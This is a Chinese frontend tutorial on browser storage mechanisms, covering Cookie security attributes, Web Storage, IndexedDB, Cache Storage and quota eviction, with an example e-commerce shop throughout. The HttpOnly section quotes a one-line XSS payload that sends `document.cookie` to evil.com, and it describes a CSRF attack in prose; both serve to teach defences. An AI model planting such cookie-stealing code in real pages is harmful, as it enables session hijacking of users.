# Browser 10 · 浏览器存储机制

上一课 `Browser 09` 里，我们用事件委托给「青帆用品 · 帆布托特包」做好了流畅的加入购物车、增减数量和规格切换。顾客兴冲冲地挑好了“松石绿 · 大号”准备下单，结果手一滑按下了 `F5` 刷新，或者误关了标签页重新点开——刚才辛辛苦苦加入购物车的商品瞬间清零，页面又变回了干干净净的初始状态！

为什么会这样？因为我们在 JavaScript 里声明的普通变量（例如 `const cart = []`）全住在渲染进程的**内存**（RAM）里。内存就像收银台边的一张临时草稿纸：读写飞快，但只要页面一刷新、JS 运行环境重新初始化，草稿纸立刻被当场撕毁。

想让网页拥有“跨刷新、跨会话甚至跨离线”的记忆力，就必须把数据存进浏览器内置的**本地硬盘储物柜**里。现代浏览器一共提供了五大核心存储机制：**Cookie**、**localStorage**、**sessionStorage**、**IndexedDB** 与 **Cache Storage**。

很多同学在项目里不管三七二十一，把登录态、主题色、几千条商品数据全往 `localStorage` 里一把梭，结果轻则页面掉帧崩溃，重则埋下高危安全漏洞。这一课，我们把这五个“储物柜”彻底拆开，讲透它们的底层差异、安全红线与高级前端工程师的工程选型法则！

---

## 一、全景总览：五大浏览器“储物柜”与选型决策树

如果把「青帆商城」比作一座大型购物中心，浏览器为它配了 5 种定位截然不同的储物设施：

1. **`Cookie`（胸前的随身通行证）**：容量极小（约 4KB），但它是唯一一张**每次进出大门都要自动掏给保安（服务器）看**的卡片。
2. **`localStorage`（带永久钥匙的长期寄存柜）**：容量约 5MB，只在本地使用、绝不随请求上传；关店重启东西还在，而且同品牌的所有分店窗口（同源标签页）都能打开同一个柜子。
3. **`sessionStorage`（单次进店的临时手环柜）**：容量同样约 5MB，但不跨窗口共享，只绑定当前这一扇标签页——刷新页面时还在，一旦把标签页关掉，柜子瞬间清空。
4. **`IndexedDB`（地下三层的智能大货仓）**：容量高达几百 MB 甚至数 GB，能直接存放复杂的 JS 对象、图片与文件二进制块，支持建索引快速检索，且全程**异步读写**不堵大门。
5. **`Cache Storage`（门廊旁的请求-响应复印墙）**：专门按“HTTP 请求 -> HTTP 响应”成对缓存 HTML、CSS、JS、图片等整包网络资源，是实现离线访问与秒开体验的黄金仓库。

把五大存储的核心特性拉到同一张全景对比表里，底层规律一眼看穿：

| 对比维度 | Cookie | localStorage | sessionStorage | IndexedDB | Cache Storage |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **生活比喻** | 随身通行证 | 长期共享寄存柜 | 单页临时手环柜 | 地下大型智能货仓 | 网络响应复印墙 |
| **典型容量** | 约 4KB（单条，每域限数量） | 约 5MB（按源计） | 约 5MB（按源 + 标签页） | 数百 MB 至数 GB（动态配额） | 数百 MB 至数 GB（共享动态配额） |
| **生命周期** | 会话级，或到 `Expires`/`Max-Age` 过期 | 永久持久化，直到代码或用户清除 | 仅当前标签页存活，关闭即销毁 | 永久持久化（受磁盘 LRU 策略约束） | 永久持久化（受磁盘 LRU 策略约束） |
| **随 HTTP 请求自动发送** | **是**（匹配 Domain/Path 即携带） | 否 | 否 | 否 | 否（由代码或 Service Worker 主动拦截读取） |
| **作用域隔离** | `Domain` + `Path`（不区分端口） | 同源（所有同源标签页共享） | 同源 + **单标签页隔离** | 同源（跨标签页与 Worker 共享） | 同源（主线程与 Service Worker 共享） |
| **读写模式与主线程** | 同步操作 `document.cookie` | **同步阻塞主线程** | **同步阻塞主线程** | **异步非阻塞**（事务型） | **异步非阻塞**（Promise） |
| **支持数据类型** | 纯文本键值对 | 纯字符串（对象需 JSON 序列化） | 纯字符串（对象需 JSON 序列化） | 结构化对象、Date、Map、Blob、File | `Request` 与 `Response` 对象对 |
| **核心适用场景** | 会话鉴权、服务端识别状态 | 主题偏好、非敏感轻量持久化 | 分步表单草稿、单页临时状态 | 大量离线数据、富文本草稿、本地索引 | 静态资源离线缓存、PWA 秒开 |

拿到一个真实业务需求时，到底该用哪一个？直接沿着下面这张工程选型决策树走一遍，10 秒做出精准判断：

```mermaid
flowchart TD
  Start["拿到一条需要本地保存的数据"] --> Q1{"需要每次发 HTTP 请求时自动带给后端校验？"}
  Q1 -->|"是（如登录 Session ID）"| A1["选 Cookie：开启 HttpOnly · Secure · SameSite"]
  Q1 -->|"否（纯前端读写使用）"| Q2{"存的是网络请求与完整响应报文（HTML/JS/图片）？"}
  Q2 -->|"是（离线秒开 · 弱网提速）"| A2["选 Cache Storage：搭配 Service Worker 拦截缓存"]
  Q2 -->|"否（业务结构化数据或文件）"| Q3{"体积大（超几百 KB）· 含 Blob 文件 · 或需按字段索引查询？"}
  Q3 -->|"是（离线商品库 · 复杂草稿）"| A3["选 IndexedDB：工程推荐 idb 或 Dexie.js 封装"]
  Q3 -->|"否（轻量键值配置）"| Q4{"只需在当前标签页临时存活，关闭标签即丢弃？"}
  Q4 -->|"是（结账表单草稿 · 单页态）"| A4["选 sessionStorage：天然多标签互不串号"]
  Q4 -->|"否（跨标签长期记住）"| A5["选 localStorage：注意 JSON 序列化与 try/catch 兜底"]
```

记住这个选型框架，接下来我们逐个钻进每个储物柜的底层机制与真实踩坑现场。

---

## 二、Cookie：~4KB 的“随身通行证”与安全三剑客

很多新手好奇：既然有了 5MB 的 `localStorage`，为什么诞生于 1994 年的 **Cookie** 至今仍是 Web 鉴权体系里无可替代的主角？答案就藏在它的工作机制里。

### 1. 为什么它最特殊？——自动随 HTTP 请求发送

HTTP 协议天生是**无状态**（Stateless）的：你 1 秒前刚登录青帆商城，1 秒后点击“查看我的订单”，在服务器眼里这就是两通完全陌生的来电。为了让服务器认出你，后端会在登录成功的 HTTP 响应里附带一个 `Set-Cookie` 响应头，往你的浏览器里种下一张小卡片。

此后，只要浏览器再次向**匹配 `Domain` 和 `Path`** 的地址发起 HTTP 请求——无论是页面跳转、`fetch` 接口请求，还是加载同源的图片、CSS、JS——浏览器都会**自动**在请求头里塞上 `Cookie: sid=qf_9f8a21...`。

这个特性是把双刃剑：
- **好处**：后端天然能在每次请求抵达时第一时间识别用户身份，甚至在服务端渲染（SSR）返回 HTML 之前就能知道该给你渲染“已登录个人中心”还是“登录按钮”。
- **性能陷阱（千万别把 Cookie 当业务垃圾桶！）**：如果你图省事，把用户昵称、收货地址、最近浏览的 20 件青帆商品 JSON 全塞进 Cookie，凑出 3.8KB。那么每次打开商品页加载 50 个同源图片和脚本时，浏览器都会把这 3.8KB 重复上传 50 次——平白多出 **190KB 的无效上行流量**！移动网络的上行带宽远小于下行带宽，这会直接拖垮整站首屏速度。

> 架构小常识：这就是为什么大型电商网站（包括 Shopify 与各大商城）都会把商品图片、JS、CSS 放到**无 Cookie 的独立静态域名**（如 `cdn.qingfan-static.com`）上——避免浏览器请求每张图片时都傻乎乎地把主站的登录 Cookie 一起发出去。

### 2. 生命周期与作用域属性

每一条 Cookie 除了 `name=value` 本体外，还可以挂载几个关键控制属性：

- **`Expires` 与 `Max-Age`（控制活多久）**：`Expires` 指定一个绝对的 GMT 过期时间点（容易受用户电脑本地时钟不准的影响）；`Max-Age` 指定从此刻起存活的**相对秒数**（例如 `Max-Age=604800` 代表 7 天，设 `0` 或负数即立刻删除），现代开发优先用 `Max-Age`，当两者同时存在时 `Max-Age` 优先级更高。如果两者都不设，它就是**会话 Cookie**（Session Cookie），在浏览器完全退出时清除（注意现代浏览器如果开启了“启动时恢复上次打开的标签页”，会话 Cookie 可能会被一并恢复，关键安全过期绝不能只依赖会话默认清除）。
- **`Domain` 与 `Path`（控制发给谁）**：`Domain` 决定哪些域名共享该 Cookie，默认仅限当前主机名；显式设为 `Domain=.qingfan.com` 则 `shop.qingfan.com` 与 `cart.qingfan.com` 都能共享。`Path` 限制仅当请求路径以该前缀开头时才携带，生产环境通常统一写 `Path=/`。

### 3. 安全三剑客：`HttpOnly`、`Secure`、`SameSite`

在高级前端工程师眼里，写好 Cookie 真正的分水岭不是会读写 `document.cookie`，而是懂不懂这三道铁门：

1. **`HttpOnly`（防 XSS 窃取凭证的第一防线）**
   假设青帆商城的评论区某天不小心出了一个 **XSS（跨站脚本注入）** 漏洞，黑客在评论里注入了一段恶意 JS。只要用户点开商品页，恶意脚本就会立刻执行 `fetch('https://evil.com/?c=' + document.cookie)` 偷走所有 Cookie。
   但只要后端下发登录凭证时加上了 **`HttpOnly`**，浏览器就会彻底对 JavaScript 隐藏这条 Cookie——你在控制台里打印 `document.cookie` 根本看不见它，但浏览器发正常网络请求时依然会自动带上它！注意：`HttpOnly` **只能由服务端通过 `Set-Cookie` 响应头设置**，前端 JS 无法自己给 Cookie 加上 `HttpOnly`。

2. **`Secure`（锁死加密隧道）**
   标记了 `Secure` 后，浏览器只会在 `https://` 加密连接里携带该 Cookie，绝对不会在公共咖啡馆的明文 `http://` Wi-Fi 里裸奔传输，堵死中间人抓包窃听（本地开发 `http://localhost` 属于安全上下文例外）。

3. **`SameSite`（狙击 CSRF 跨站请求伪造）**
   想象一个惊险场景：你刚登录完青帆商城没退出，接着在另一个标签页点开了一个中奖钓鱼网站。钓鱼网站偷偷塞了一个隐藏表单，自动向 `https://shop.qingfan.com/api/order/create` 发起 `POST` 请求。因为浏览器“见同域就自动带 Cookie”，你的登录凭证竟然被免费借给了钓鱼网站——这就是经典的 **CSRF（跨站请求伪造）**。
   `SameSite` 属性就是专门管制“跨站请求到底带不带 Cookie”的门禁，有三个取值：
   - **`Strict`（最严苛）**：只要请求不是从本站发起的，一律不带 Cookie。缺点是用户从微信、百度或邮件里点击一个链接直达青帆商品页时，首次打开会变成未登录态，普通电商体验较差，多用于网银等极高敏感系统。
   - **`Lax`（现代浏览器默认值，最推荐）**：优雅平衡安全与体验！跨站发起的 `POST` 表单提交、异步请求、图片或 `iframe` 加载**全部禁止携带 Cookie**，直接掐死绝大部分 CSRF；但用户主动点击顶层导航链接（安全 `GET` 跳转进青帆商城）**允许携带**，外链直达照样保持登录态。
   - **`None`（允许跨站）**：适用于嵌入第三方站点的客服组件或跨站单点登录，但规范强制要求**必须同时声明 `Secure`**，否则浏览器直接拒收。

一段生产级、符合安全规范的服务端登录响应头长这样：

```http
HTTP/1.1 200 OK
Set-Cookie: qf_sid=9f8a21c7e4b0d3; Path=/; Max-Age=604800; HttpOnly; Secure; SameSite=Lax
```

关于 Cookie 与 Session、JWT Token 鉴权方案的深度架构对决，我们会在**线路 6 第 09 课**继续深挖；关于 XSS 与 CSRF 完整攻防体系，还会在**线路 10 前端安全**专题彻底打穿。

---

## 三、Web Storage：`localStorage` 与 `sessionStorage`

为了解决 Cookie 容量寒酸、每次请求都要背着数据跑、以及 `document.cookie` 字符串拼接难用如噩梦的问题，HTML5 引入了 **Web Storage** API，包含 `localStorage` 与 `sessionStorage` 两兄弟。

### 1. 共同基因与核心分水岭

两兄弟拥有完全一致的简洁 API（`setItem`、`getItem`、`removeItem`、`clear`），容量通常在 **5MB 左右**（按每个源独立计算），且**永远不会自动随 HTTP 请求发送到服务器**。

它们俩的真正分水岭在于**生命周期**与**标签页作用域**：

- **`localStorage`（持久化 + 同源多标签页共享）**：数据写入本地磁盘，F5 刷新、关闭标签页甚至重启电脑后依然完好无损。更重要的是，**同源下的所有标签页共享同一份 `localStorage`**——在“标签页 A：青帆商品页”写入的数据，“标签页 B：青帆购物车页”立刻就能读到。
- **`sessionStorage`**（单标签页隔离 + 关页即焚）：它不仅按同源隔离，还按**单个标签页**（顶层浏览上下文）严格隔离！即使你同时打开两个一模一样的青帆结账页，它们的 `sessionStorage` 也是互不连通的两个抽屉。按下 F5 刷新当前页面时数据还在，但只要把这扇标签页关掉，数据立刻销毁。

> 进阶冷知识：如果你在标签页 A 里通过点击带 `target="_blank"` 的链接或 `window.open()` 打开了同源的标签页 B，浏览器在创建 B 的那一瞬间，会把 A 当时的 `sessionStorage` **浅拷贝一份快照**给 B；但从那一刻起，A 和 B 各自独立修改，互不再同步。

### 2. 实战绝技：用 `storage` 事件实现同源多标签页实时同步

在真实电商里有个非常经典的体验需求：顾客同时开着“青帆商品页”和“青帆购物车页”两个标签页。他在商品页切换了“深色模式”，或者点击了“退出登录”，怎样让隔壁的购物车页在**不刷新页面**的前提下立刻同步换肤或退出？

答案就是监听 `window` 上的 **`storage` 事件**！每当同源的**其他标签页**修改了 `localStorage`（新增、更新、删除或清空），浏览器都会自动在当前标签页触发 `storage` 事件，并把变更的 `key`、`oldValue`、`newValue` 亲手递给你：

```js
// 在「标签页 B：青帆购物车页」监听同源其他标签页对 localStorage 的改动
window.addEventListener('storage', (event) => {
  // 注意：storage 事件只在“其他同源标签页”触发，写入数据的当前标签页本身不会触发！
  if (event.key === 'qf_theme') {
    document.documentElement.dataset.theme = event.newValue || 'light';
  }

  if (event.key === 'qf_logout_signal') {
    // 收到隔壁标签页发出的退出信号，立刻同步清理当前页登录态
    console.log('检测到其他标签页已退出登录，正在同步状态...');
  }
});
```

这一招零后端成本、零轮询开销，是中高级前端处理多标签页状态一致性的必备利器（更复杂的跨标签双向通信还可以配合 `BroadcastChannel` API）。

### 3. 工程落地必避的 4 个深坑

看似简单的 `localStorage`，在生产环境里却经常成为白屏事故的元凶。下面 4 个坑，写代码前务必刻在脑子里：

1. **坑 1：只认字符串，直接存对象变废品**
   Web Storage 的键和值都**只能是字符串**。如果你直接写 `localStorage.setItem('cart', { count: 2 })`，浏览器会悄悄调用 `.toString()`，存进去的是毫无意义的 `"[object Object]"`！存取对象必须配合 `JSON.stringify()` 与 `JSON.parse()`，同时牢记 JSON 序列化会丢失 `undefined`、`Function`、并把 `Date` 转成字符串。
2. **坑 2：不加 `try / catch` 直接裸调，分分钟线上白屏**
   在以下三种真实场景下，访问或写入 `localStorage` 会直接抛出同步异常：
   - 写入超出 ~5MB 上限，抛出 **`QuotaExceededError`**；
   - 部分浏览器的严格隐私模式、嵌入式 WebView 或被用户禁用站点存储时，连读取 `window.localStorage` 属性本身都会抛出 **`SecurityError`**；
   - 缓存字符串被旧版本代码或用户手动在 DevTools 改坏，`JSON.parse()` 直接抛出 **`SyntaxError`**。
3. **坑 3：同步 I/O 阻塞渲染主线程**
   回忆 `Browser 01` 的主线程铁律：`localStorage.getItem / setItem` 是**同步阻塞**操作！如果往里面塞进 2MB 的商品目录大 JSON，每次页面启动都要在主线程上同步读盘 + 同步 `JSON.parse`，可能直接卡住主线程几十到上百毫秒，导致首屏交互发僵、动画掉帧。
4. **坑 4：严禁存放明文密码、支付卡号或高危凭证**
   `localStorage` 没有任何类似 `HttpOnly` 的保护罩！页面上引入的任何第三方统计脚本、客服插件，或者一处不起眼的 XSS 漏洞，都能一行代码把整个 `localStorage` 全部打包偷走。因此**只放非敏感的偏好、草稿或可重建缓存**，切忌把核心安全防线押在它身上。

下面是一个生产级、自带过期时间（TTL）与异常兜底的轻量封装范式，可以直接放进你的工具库：

```js
// 生产级安全 localStorage 封装：自动序列化 + TTL 过期 + 异常兜底
export const safeStorage = {
  set(key, value, ttlMs = null) {
    try {
      const payload = {
        value,
        expiresAt: ttlMs ? Date.now() + ttlMs : null,
      };
      window.localStorage.setItem(key, JSON.stringify(payload));
      return true;
    } catch (err) {
      // 捕获 QuotaExceededError 或隐私模式 SecurityError，优雅降级不炸页面
      console.warn('[safeStorage] 写入失败，已降级处理:', err.name);
      return false;
    }
  },

  get(key, fallback = null) {
    try {
      const raw = window.localStorage.getItem(key);
      if (!raw) return fallback;
      const payload = JSON.parse(raw);
      if (payload.expiresAt && Date.now() > payload.expiresAt) {
        window.localStorage.removeItem(key);
        return fallback;
      }
      return payload.value;
    } catch {
      return fallback;
    }
  },
};
```

---

## 四、IndexedDB：百 MB 到 GB 级的浏览器本地数据库

现在给青帆商城加一个更硬核的需求：我们要给线下门店导购做一套“离线平板端商品手册”，需要在平板浏览器里提前缓存 **5,000 条 SKU 商品信息**以及对应的**高清商品详情图（二进制文件）**，还要支持断网时按“商品分类 + 价格区间”在 10 毫秒内查出结果。

这下 `localStorage` 彻底投降了：5MB 容量装不下、存图片还得转体积膨胀 33% 的 Base64 字符串、同步读取 5,000 条数据直接把渲染主线程冻死、更别提按字段条件筛选了。

这时候，浏览器真正的重型数据库——**IndexedDB** 闪亮登场！

### 1. IndexedDB 的四大核心特质

- **海量异步存储，不卡主线程**：动态配额轻松达到几百 MB 甚至数 GB；更重要的是，它的每一次打开、读写与查询全部是**异步非阻塞**的，就算后台一口气写入 500 条青帆商品记录，前台页面的滚动与点击动画依然丝般顺滑。
- **直接存复杂对象与二进制文件**：底层采用**结构化克隆算法**（Structured Clone Algorithm），无需手写 `JSON.stringify`。普通的 JS 对象、数组、`Date`、`RegExp`、`Map`、`Set`，甚至 `Blob`、`File` 和 `ArrayBuffer` 都能原样存入、原样取出。
- **面向对象仓库 + 高效索引**：它不是写 SQL 语句的关系型数据库，而是类 NoSQL 的**对象仓库**（Object Store）。每条记录有一个唯一主键（`keyPath`，如 `skuId`），你还可以为高频查询字段（如 `category`、`price`）建立**索引**（Index），配合 `IDBKeyRange` 做范围查询，速度比把数组全捞出来 `.filter()` 快几个数量级。
- **事务性保障（Transactional）**：所有数据操作都包裹在**事务**（`readonly` 只读或 `readwrite` 读写）里执行。如果批量写入 500 条商品到第 320 条时突然出错，整笔事务会自动回滚，绝不会留下“写了一半的残缺脏数据”。

### 2. 原生 API 痛点与现代工程最佳实践

为什么很多前端一听 IndexedDB 就头疼？因为它的原生规范诞生在 `Promise` 和 `async / await` 普及之前，基于老派的 DOM 事件回调（`onsuccess`、`onerror`、`onupgradeneeded`），哪怕写一个“打开数据库 -> 建仓库 -> 写一条数据”都得嵌套几十行代码。

你只需要记住原生生命周期里最关键的一条规则：**只有在数据库首次创建，或版本号 `version` 增大时，才会触发 `upgradeneeded` 事件；也只有在这个事件里，才允许创建或修改对象仓库（Object Store）与索引！**

在真实工程项目（如 Notion、Figma、大型离线编辑器与离线电商 PWA）中，几乎不会手撸冗长的原生回调，而是使用成熟的轻量 Promise 封装库：
- **`idb`**（Google Chrome 团队成员维护，gzip 仅 ~1.2KB）：几乎 1:1 映射原生能力，但把所有事件全变成了丝滑的 `async / await`。
- **`Dexie.js`**：功能更强的现代封装，提供类似 ORM 的链式查询语法（如 `db.products.where('price').between(100, 300).toArray()`），极适合复杂离线应用。

用 `idb` 封装给青帆商城写入并查询商品，代码瞬间清爽到像在写普通业务函数：

```js
import { openDB } from 'idb';

// 1. 打开数据库（版本号升级时建对象仓库与索引）
const db = await openDB('qingfan-catalog', 1, {
  upgrade(database) {
    const store = database.createObjectStore('products', { keyPath: 'skuId' });
    store.createIndex('by-category', 'category');
  },
});

// 2. 异步写入商品对象（可直接携带图片 Blob，绝不阻塞主线程）
await db.put('products', {
  skuId: 'QF-TOTE-GREEN-L',
  name: '青帆帆布托特包 · 松石绿大号',
  category: 'bags',
  price: 189,
  updatedAt: new Date(),
});

// 3. 通过索引极速查出所有箱包类商品
const bags = await db.getAllFromIndex('products', 'by-category', 'bags');
```

---

## 五、Cache Storage、同源隔离与配额淘汰机制

讲完存业务数据的前四个储物柜，最后认识第五位重量级选手，并补全浏览器底层的**安全边界与磁盘淘汰规则**——这也是区分普通页面开发与高级前端架构师的关键一环。

### 1. Cache Storage：专为 HTTP 资源打造的离线加速仓

如果说 IndexedDB 存的是“结构化业务数据”（商品 JSON、草稿记录），那么 **`Cache Storage`** 存的就是“完整的网络响应快照”——键是 HTTP **`Request`**，值是对应的 HTTP **`Response`**（包含状态码、响应头和二进制响应体）。

通过全局对象 `caches`（全程返回 Promise，完全异步），你可以轻松把青帆商城的首页 HTML、核心 CSS/JS 文件、品牌 Logo SVG 甚至特定接口的响应整包存起来：

```js
// 打开名为 qingfan-static-v1 的资源缓存仓
const cache = await caches.open('qingfan-static-v1');
// 拉取并按 Request -> Response 成对存入
await cache.addAll(['/', '/styles/main.css', '/scripts/app.js']);
// 后续直接按请求匹配命中，0 网络延迟取出响应
const cachedResponse = await cache.match('/styles/main.css');
```

它最大的威力，在于**主线程与 Service Worker 线程都能共同访问它**。当我们在下一课请出 Service Worker 拦截全站网络请求时，`Cache Storage` 就是让青帆商城在地铁隧道断网也能秒开的核心弹药库！

### 2. 同源隔离与容易踩坑的 Cookie 例外

为了防止恶意网站偷窥青帆商城的用户数据，浏览器以**源**（Origin = 协议 + 域名 + 端口）为界，为 `localStorage`、`sessionStorage`、`IndexedDB` 与 `Cache Storage` 筑起了铜墙铁壁：
- `https://shop.qingfan.com` 与 `http://shop.qingfan.com`（协议不同）-> 完全隔离；
- `https://shop.qingfan.com` 与 `https://m.qingfan.com`（子域不同）-> 完全隔离；
- `http://localhost:3000` 与 `http://localhost:5173`（端口不同）-> 完全隔离。

**唯一需要警惕的历史遗留例外就是 Cookie！** Cookie 诞生早于现代同源策略的精细化演进，它的作用域只看 `Domain` 和 `Path`——**不区分端口**，而且如果没加 `Secure` 属性，同一域名下的 `http://` 和 `https://` 甚至能互相共享 Cookie！这也是为什么在本地多端口调试项目时，经常出现 `localhost:3000` 登录后把 `localhost:5173` 的 Cookie 串掉的诡异现象。

### 3. 动态配额查询与 LRU 淘汰机制

你可能会问：IndexedDB 和 Cache Storage 能存好几个 G，那岂不是打开 100 个网站就能把用户手机硬盘塞爆？

当然不会。浏览器对整个源的存储空间实行统一的**配额管理**（Storage Quota）与**淘汰策略**（Eviction）：

```mermaid
flowchart LR
  W["网页发起写入：IndexedDB / Cache Storage"] --> Q{"检查当前 Origin 存储配额"}
  Q -->|"配额充足"| OK["写入成功并落盘"]
  Q -->|"超出单源上限"| ERR["抛出 QuotaExceededError 异常"]
  OK --> P{"系统磁盘空间是否告急？"}
  P -->|"充足"| KEEP["正常长期保留"]
  P -->|"磁盘紧张触发回收"| EVICT["按 LRU 最近最少使用策略：整源清理 Best-Effort 站点数据"]
  EVICT --> PERSIST["已授权 Persistent 持久化模式的站点受优先保护"]
```

作为高级前端，需要掌握两个标准 Storage Manager API：
1. **实时探测剩余配额**：调用 `const { usage, quota } = await navigator.storage.estimate()`，即可拿到当前站点已用字节数（`usage`）和浏览器分配的总配额上限（`quota`），在做大体积离线缓存前可以先算账再动手，避免中途爆错。
2. **理解默认淘汰与持久化申请**：默认所有站点都是**尽力而为**（Best-Effort）模式。一旦用户设备硬盘告急，浏览器就会按照 **LRU**（Least Recently Used，最近最少使用）算法，把最久没访问过的整个站点数据一键清零（注意是**整源清理**，不会删一半留一半，防止数据库和缓存版本错乱）。通过 `await navigator.storage.persist()` 可以向浏览器申请升级为**持久化存储**，降低被自动清理的概率。

但无论如何，请牢记大型前端项目的终极架构铁律：**浏览器本地存储永远只是加速缓存或临时副库，服务端数据库才是唯一的真实数据源（Single Source of Truth）。** 用户的核心订单、余额、不可丢失的创作成果，必须及时同步回服务端，绝不能把命脉只押在用户随时可能清理的浏览器储物柜里。

---

## 六、本课核心地图与下一课预告

学完这一课，把青帆商城的五大存储落地口诀收入工具箱：

- **身份鉴权随请求走** -> `Cookie`（必须配齐 `HttpOnly` + `Secure` + `SameSite=Lax`，绝不乱塞业务大 JSON）；
- **轻量配置跨页持久** -> `localStorage`（用 `JSON` + `try/catch` + TTL 封装，借 `storage` 事件联动多标签页，忌存敏感凭据与大对象）；
- **单页草稿关页即焚** -> `sessionStorage`（天然隔离多标签页表单，防止用户双开页面串号）；
- **海量结构与文件检索** -> `IndexedDB`（异步事务不卡主线程，工程上善用 `idb` / `Dexie.js`）；
- **网络响应离线加速** -> `Cache Storage`（成对存储 `Request`/`Response`，静待 Service Worker 调度）。

**下一课预告（`Browser 11 · Web Worker 与 Service Worker`）**：今天认识了与 Service Worker 天生搭档的 `Cache Storage`，也一定还记得 `Browser 01` 里渲染主线程一旦遇到密集计算（例如前端压缩高清商品图、解析万行导出报表）就会冻住画面的老痛点。浏览器怎样开辟独立的后台线程替主线程扛下重活？又怎样让 Service Worker 化身为“本地代理服务器”，联手 `Cache Storage` 让青帆商城在断网时也能瞬间秒开？下一课，全面解锁 **Web Worker 与 Service Worker**！

### 权威延伸阅读

- [MDN · Storage quotas and eviction criteria（浏览器存储配额与淘汰机制权威指南）](https://developer.mozilla.org/en-US/docs/Web/API/Storage_API/Storage_quotas_and_eviction_criteria)
- [MDN · Using HTTP cookies（HTTP Cookie 规范与安全属性详解）](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Cookies)
